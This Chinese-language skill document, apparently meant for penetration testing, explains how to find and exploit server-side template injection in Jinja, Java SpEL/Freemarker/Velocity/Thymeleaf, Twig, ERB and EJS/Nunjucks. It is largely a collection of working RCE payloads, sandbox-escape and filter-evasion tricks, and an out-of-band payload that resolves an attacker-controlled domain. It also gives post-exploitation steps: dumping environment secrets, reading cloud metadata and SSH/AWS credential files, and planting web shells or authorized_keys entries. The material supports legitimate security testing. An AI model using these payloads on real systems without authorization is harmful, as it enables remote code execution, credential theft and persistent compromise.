---
name: ssti
description: 用户输入作为模板引擎语法而非数据解析时触发的服务端模板注入测试，覆盖 Jinja/Mako/Velocity/Freemarker/Thymeleaf/Twig/Handlebars/EJS/ERB，含引擎指纹识别、沙箱逃逸及 RCE 利用链
---

# 服务端模板注入（Server-Side Template Injection）

SSTI 发生在用户输入作为语法而非数据到达模板引擎时——`{{user_input}}` 通过 Jinja 渲染、`${user_input}` 通过 Velocity / SpEL、`<%= user_input %>` 通过 ERB / EJS。最终影响几乎总是 RCE，因为模板引擎旨在计算表达式，且大多数引擎泄露了对宿主语言运行时的访问（Python 内置函数、Java 反射、JavaScript 原型）。发现成本低——一个 `{{7*7}}` 探测——但到达 RCE 的利用链因引擎而异，因此引擎指纹识别是关键步骤。

## 攻击面

**到达渲染器的输入形状**
- 表单字段、查询/路径/请求头值、cookies、JSON/GraphQL 变量
- 由文档/报告模板处理的文件名和文件元数据
- 邮件主题/正文/模板选择器字段
- 主题/定制端点（CSS / HTML 生成、仪表盘组件、webhook 载荷模板）
- 通过下游模板层渲染的 Markdown / WYSIWYG 内容

**允许注入的代码模式**
- 用户输入在 `render(template_str)` 之前拼接到模板字符串中，而非作为上下文变量传递给 `render(template_obj, context)`
- 面向租户/管理员的"模板编辑器"功能，其中*模板本身*是用户可控的
- `format()` / `sprintf()` / printf 风格链，带有模板下游的用户控制格式化字符串
- 其字符串随后通过模板进行计算的 YAML / TOML / JSON 值

**涉及的引擎**
- Python：Jinja2、Mako、Django（有限）
- Java：Velocity、Freemarker、Thymeleaf（带 SpEL）、JSP EL
- JS / Node：Handlebars、Nunjucks、EJS、Pug、Marko、Dust
- Ruby：ERB、Haml、Slim
- PHP：Twig、Smarty、Blade
- .NET：Razor、RazorEngine

## 高价值目标

- 邮件渲染流水线（主题/正文/"发件人"模板）
- PDF / 报告生成器（服务器端渲染 → 无头浏览器）
- CMS 主题和插件编辑器
- Webhook 和通知载荷模板
- 插值字符串的 API 响应格式化器（分页标签、错误消息、自定义字段渲染）
- 管理员/租户模板编辑器——显式的"编辑你的模板"功能

## 信息收集

### 注入点

- 提交一个良性字符串并在响应中 grep（HTML、JSON、邮件、PDF）查找逐字反射
- 用户输入最终出现在明显被模板化的值中的任何地方（预览面板、"你的消息将看起来像…"面板）都是高信号
- 检查错误页面——许多引擎在堆栈跟踪中泄漏模板语法

### 引擎指纹识别

经典的差异探测——大多数引擎恰好计算以下之一，从而暴露身份：

| 探测载荷 | 渲染结果 | 引擎家族 |
|---|---|---|
| `{{7*7}}` | `49` | Jinja2 / Twig / Nunjucks |
| `{{7*'7'}}` | `7777777`（Jinja）或 `49`（Twig） | 区分 Jinja 和 Twig |
| `${7*7}` | `49` | Velocity / Freemarker / SpEL / JSP EL / Thymeleaf |
| `<%= 7*7 %>` | `49` | ERB / EJS |
| `#{7*7}` | `49` | Pug / 某些 Ruby 上下文 |
| `{{= 7*7 }}` | `49` | doT.js |

对于 Thymeleaf 特有，`*{...}` 选择表达式形式也会计算但仅在 `th:object` 范围内；`${...}` 是通用探测。

次要信号：错误消息文本（堆栈跟踪中的引擎名称）、注释语法差异（`{# #}` Jinja vs `<%# %>` ERB vs `{* *}` Smarty）、过滤器语法（`|` vs `:` vs 空格）。

### 盲探测

当输出未反映时：

- **基于时间**：触发宿主机语言 sleep 的载荷（Jinja 的 `{{''.__class__.__mro__[1].__subclasses__()[<idx>](...)}}`，SpEL 的 `${T(java.lang.Thread).sleep(5000)}`，ERB 的 `<%= sleep(5) %>`）
- **OAST**：执行 DNS 查找或 HTTP 获取到攻击者基础设施的载荷（`{{request.application.__globals__.__builtins__.__import__('socket').gethostbyname('x.attacker.tld')}}`）
- **长度 / ETag 差异**：计算后改变响应体长度的载荷，即使值不直接可见

## 关键漏洞

### Jinja2 / Mako（Python）

经典的 Python 类遍历——每个对象暴露其方法解析顺序（MRO），最终到达 `object`，进而暴露解释器中加载的每个子类，包括 `subprocess.Popen` 等：

```jinja
{{''.__class__.__mro__[1].__subclasses__()}}
```

定位有用的子类并调用它。当通过 globals 可到达内置函数时的常见利用链：

```jinja
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

沙箱绕过：即使使用 `SandboxedEnvironment`，属性查找技巧（`|attr('__class__')`）和 `request.environ` 访问可以重新引入可达性。检查应用是否将 `request`、`config`、`cycler` 或任何框架全局变量暴露到模板上下文中。

### Velocity / Freemarker / Thymeleaf（Java）

SpEL（Spring 表达式语言）——被 Thymeleaf 和各种 Spring 组件使用——通过 `T()` 类型运算符到达 `Runtime`。注意 `Runtime.exec()` 返回 `java.lang.Process` 对象，其 `toString()` 是 `"Process[pid=...]"`，**不是**命令的标准输出。要获得反射输出需要消耗进程的 `InputStream`：

```spel
${T(java.lang.Runtime).getRuntime().exec('id')}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

第一种形式确认执行（渲染的 Process 对象证明调用已运行）；Scanner 形式普遍可用；`IOUtils` 形式在 Apache Commons IO 在类路径上时更短。对于盲上下文，通过 OAST 或 sleep 验证。

Freemarker 的 `freemarker.template.utility.Execute` 是经典的 RCE 利用链（当未被禁止时），与 `Runtime.exec` 不同，它直接将命令输出作为字符串返回：

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```

Velocity 的利用链通常不直接在上下文中包含 `$Runtime`——这不是标准的 Velocity 内置函数。可移植的方法是从任何可到达的对象通过字符串类反射：

```velocity
#set($s = "")
#set($r = $s.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null))
$r.exec("id")
```

这需要默认的 `UberspectImpl`（Velocity 1.x 和未使用 `SecureUberspector` 的 Velocity 2.x）；同样的 `Process.toString()` 注意事项适用——如果需要反射输出，通过 `Scanner` 或 `BufferedReader` 捕获 stdout。如果应用程序使用 Velocity Tools，`$class`（一个 `ClassTool`）通常在作用域内，大大缩短了利用链。

Thymeleaf SSTI 需要控制*模板源代码*，而不仅仅是绑定到模板的模型变量——正常的 Spring MVC 绑定将 `${userInput}` 渲染为值，不会重新计算为 SpEL。可利用的面是 `templateEngine.process(userControlledString, ctx)`、管理员可编辑的邮件/通知模板，以及由用户输入组成的模板片段。当该面存在时，相同的 SpEL 载荷适用：

```html
<div th:utext="${T(java.lang.Runtime).getRuntime().exec('id')}"></div>
<div th:utext="${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}"></div>
```

将其与正常的模型绑定混淆会产生误报——在标注前确认模板源代码本身是否受攻击者影响。

### Smarty / Twig / Blade（PHP）

Twig 沙箱绕越是版本特定的。经典的历史利用链（Twig 1.x）将 `system` 注册为未定义过滤器回调，然后通过过滤器管道调用它：

```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

这已被修补——在 Twig 2.x / 3.x 中 `_self` 以字符串形式返回模板名称，不再暴露 `.env`。现代绕越取决于加载了哪些扩展和活动的沙箱策略；查阅 Twig 发布的安全公告了解当前状态，并使用版本特定的利用链（过滤器/函数滥用、某些配置中对 `_context` 的反射）进行探测。

Smarty 的 `{php}...{/php}` 曾是历史性的 RCE 原语；在 Smarty 3 中弃用，在 4 中移除。在现代 Smarty 上，攻击面是静态方法调用和模板对象反射——`{$smarty.template_object->smarty->...}` 回溯到 Smarty 引擎，对白名单类的直接静态调用（例如配置错误的安装上的 `{Smarty_Internal_Write_File::writeFile(...)}`）到达文件系统。在假设 Smarty 已加固之前尝试两种方式。

Blade（Laravel）在首次渲染时将模板编译为 PHP 并缓存编译输出，因此危险路径是运行时：`Blade::render($userControlledString, ...)`、`Blade::compileString(...)` 带用户输入，或任何用户输入组成的可到达 `@php ... @endphp` 块——三者都是直接的 RCE。

### ERB / Haml（Ruby）

直接的 Ruby 计算——反引号是*反射*命令输出的最短路径：

```erb
<%= `id` %>
<%= IO.popen('id').read %>
<% require 'open3'; out, _ = Open3.capture2('id'); %><%= out %>
<%= system('id') %>
```

前三个将命令的 stdout 渲染到响应中。`system('id')` 返回 `true`/`false` 并将命令输出打印到*服务器*的 stdout，而非 HTTP 响应体——用于确认执行成功但不用于捕获输出。当响应不反映任何内容时，与 OAST 或副作用（文件写入、DNS 查找）配合使用。

Haml 是不同语法下的相同风险面。从任何可到达对象链式调用的 `instance_eval` / `class_eval` 变成 RCE。

### Handlebars / Nunjucks / EJS（JavaScript）

EJS 计算内联 JavaScript：

```ejs
<%= require('child_process').execSync('id').toString() %>
```

Nunjucks 通过对可到达对象的构造函数遍历：

```nunjucks
{{range.constructor("return require('child_process').execSync('id')")()}}
```

Handlebars 本身较难（默认帮助器受限），但将参数传递给 `eval`、`Function` 或 `child_process` 的自定义帮助器会重新打开攻击面。同时探测原型污染作为 SSTI 放大器——一旦 `Object.prototype` 被污染，下游模板逻辑可能执行攻击者控制的代码路径。

## 绕过技术

**沙箱逃逸——通用模式**
- **属性查找替代直接访问**：`{{x.__class__}}` 被阻止？尝试 `{{x|attr('__class__')}}`
- **类遍历恢复已删除的内置函数**：`{{[].__class__.__base__.__subclasses__()}}` 枚举所有已加载的类
- **字符串构造函数技巧**：当字面量 `__import__` 被过滤时，使用 `'__import__'.__class__` 等
- **过滤器/函数别名**：通过不同名称到达同一可调用对象——找到一个不在禁止列表中的
- **隐式转换**：对象的 `__str__` / `toString` 触发代码，通过拼接强制调用

**过滤器和解析器规避**
- 关键字中的空白/大小写变体：`{{7 *7}}`、`{{ 7*7 }}`、`{{7*7}}`
- 字符串拼接组装被禁止的标识符：`{{('__cl'+'ass__')}}`、`{{request|attr('__cl'~'ass__')}}`——分割令牌而不使用注释（Jinja 的词法分析器在表达式模式内不识别 `{#`，因此 SQL 风格的 `/**/` 令牌分割在此不起作用）
- 编码分层：载荷以 URL 编码到达，JSON 解码，然后模板渲染——选择在过滤器中存活但在渲染前被解码的编码
- 运算符优先级技巧：`((7)*(7))`、`7**7`、`7+0+7`
- 空字节截断：`{{x%00.evil}}`——对某些模板前过滤器终止载荷，但模板解析器不终止
- Unicode 规范化：智能引号、全角数字——绕过简单的禁止列表，在渲染期间规范化回来

**多语言和链式计算**
- 多引擎流水线：引擎 A 的输出送入引擎 B——构造在两个引擎中都有效的载荷，或从 A 逃逸并注入 B
- 嵌入模板中的 Markdown / RST——Markdown 解析器可能剥离你的载荷，但代码块存活并到达模板
- 格式化字符串 → 模板：printf 风格格式化在模板渲染前应用；作为格式化字符串惰性但作为模板活跃的载荷

## RCE 原语

**按语言的直接命令执行**
- Python：`os.system`、`os.popen`、`subprocess.run`、`subprocess.Popen`、`__import__('os').system`
- Java：`Runtime.getRuntime().exec`、`ProcessBuilder`、`freemarker.template.utility.Execute`
- Ruby：反引号、`system`、`exec`、`Open3.capture2`、`IO.popen`、`%x{}`
- JavaScript / Node：`require('child_process').execSync` / `exec` / `spawn`；在需要嵌套模块加载时使用 `require.main.require(...)`（`process.mainModule` 是较旧形式，自 Node 14 已弃用但仍在大多数 CJS 上下文中存在）
- PHP：`system`、`passthru`、`exec`、`shell_exec`、反引号、`popen`

**间接 / 第二阶段**
- 文件写入 webroot → 通过后续 HTTP 请求触发（当 shell 执行被阻止但文件写入未被阻止时）
- 定义内联函数/宏，在下次渲染时运行
- 通过模板调用的不安全反序列化利用链（Java `ObjectInputStream`、Python `pickle`、PHP `unserialize`）
- 当 shell 执行不产生可观察输出时的 DNS / HTTP 窃取

## 后渗透利用

- 环境转储（`env`、`os.environ`、`System.getenv`）——凭据、云元数据令牌、内部 URL
- 云元数据获取（`http://169.254.169.254/latest/meta-data/`、`http://metadata.google.internal/`）——IAM 令牌
- 读取文件系统密钥（`.env`、`.aws/credentials`、`~/.ssh/`、`/proc/self/environ`）
- 通过内部 HTTP 横向移动——从渲染主机可到达的服务网格端点
- 持久化：cron、定时任务、systemd 单元、`~/.ssh/authorized_keys`、webroot 中的 web shell

## 测试方法论

1. **找到模板化输入**——服务器明显模板化了用户输入的任何地方（预览面板、邮件预览、动态仪表盘、自定义字段）
2. **指纹引擎**——运行差异探测表；用第二个探测确认
3. **确认计算，而非反射**——`{{7*7}}` 渲染为 `49`（而非字面 `{{7*7}}`）是 XSS 和 SSTI 之间的分界线
4. **探测沙箱状态**——尝试 `{{self}}`、`{{config}}`、`{{request}}`、`{{cycler}}`（Jinja）；`${self}`、`${T(java.lang.Class)}`（Java）；`<%= self %>`（Ruby）——可到达的全局变量是利用链池
5. **枚举利用链**——Python / Node 的类遍历、Java 的反射、Node 的 `require` 链
6. **到达 RCE**——选择从当前上下文到 shell 等效原语的最短利用链
7. **验证副作用**——DNS 回调、文件写入、sleep——任何证明执行的可观察结果

## 验证

1. 展示两个不同表达式的计算输出（`{{7*7}}` → `49` 和 `{{7*8}}` → `56`）以排除巧合或硬编码反射
2. 演示对象访问（`{{self.__class__}}`、`${T(java.lang.Class)}`）确认运行时反射
3. 演示副作用——DNS 查找到攻击者控制的域名、可测量的 sleep 差异、写入已知路径的文件
4. 对于 RCE：命令输出在响应中捕获、文件已写入，或包含命令输出的 OAST 回调
5. 提供最小载荷——到达 RCE 的最简单表达式，而非包罗万象的多语言载荷

## 误报判定

- 模板语法字面反射（`{{7*7}}` 渲染为 `{{7*7}}`）——那是 XSS 形状的，不是 SSTI
- 沙箱环境中反射成功但可到达的对象未暴露有用内容（Jinja `SandboxedEnvironment` 上下文中无 `request` / `config`）
- 客户端模板引擎（运行在浏览器中的 Vue、Angular、Mustache）——那是客户端模板注入，不同影响（XSS，非 RCE）
- Markdown / 静态站点生成器仅在构建时模板化，无用户输入到达构建过程
- 输出在显示前被 HTML 转义的引擎，将计算掩盖为 XSS 式反射——使用非 HTML 探测（`{{7*7}}` 数值）验证

## 影响

- 渲染主机上的远程代码执行（默认结果——几乎每个引擎都有一条路径到达）
- 通过利用链的服务器端数据窃取（文件系统、环境变量、内部 HTTP）
- 从沦陷主机通过元数据服务访问实现云凭据窃取
- 从渲染器可到达的内部服务横向移动
- 通过 web shell 或服务账户密钥植入实现持久化后门
- 当模板化内容是构建产物时的构建/供应链沦陷

## 专家技巧

1. 在庆祝之前始终用第二个数学探测（`{{7*8}}`）确认——单次反射 `49` 可能是巧合
2. 先引擎指纹，后利用链——错误引擎的载荷是浪费的请求和 WAF 日志中的噪声
3. 对于 Jinja，最高收益的可到达全局变量因框架而异（Flask 中的 `request`、始终存在的 `config`、较旧 Jinja 中的 `cycler`）；在遍历子类之前尝试所有三个
4. SpEL 在 Spring 栈中无处不在——Thymeleaf、Spring Security 表达式语言、Spring Cloud Gateway 路由；相同的载荷形状（`${T(java.lang.Runtime)...}`）在所有它们上工作
5. EJS / Nunjucks 在 Express / Koa 应用中常见——`require('child_process').execSync('id')` 如果 `require` 在作用域内（EJS），或通过 Nunjucks 的 `range.constructor("return require('child_process')...")()` 逃逸；`process.mainModule.require(...)` 是较旧形式，自 Node 14 已弃用
6. 沙箱逃逸通常只差一层间接——`attr` 查找、构造函数遍历、MRO 遍历；大多数"沙箱化"环境仍可到达运行时，如果你通过属性访问而非直接引用
7. 输出未反映？基于时间和 OAST 与 SQLi 一样有效——SpEL 的 `${T(java.lang.Thread).sleep(5000)}`，Jinja 的 `{{cycler.__init__.__globals__.__import__('time').sleep(5)}}`（或 Flask 中的 `request.application.__globals__.__builtins__` 遍历）——裸的 `__import__` 不在模板命名空间中，会引发 `UndefinedError`
8. 邮件预览和 PDF 生成器是金矿——它们通常与公共站点使用相同的引擎，但暴露于较少验证的输入流

## 总结

SSTI 与相同语法位置的 XSS 根本不同：载荷在服务器上，在宿主语言中，使用引擎暴露的任何对象运行。通过数学探测表的引擎指纹识别立即缩小搜索空间。从那里是沙箱的禁止列表和语言的反射能力之间的竞赛——而语言通常获胜。将任何到达模板渲染器（而非模板化上下文变量）的用户输入视为 RCE 形状的，直到证明已沙箱化。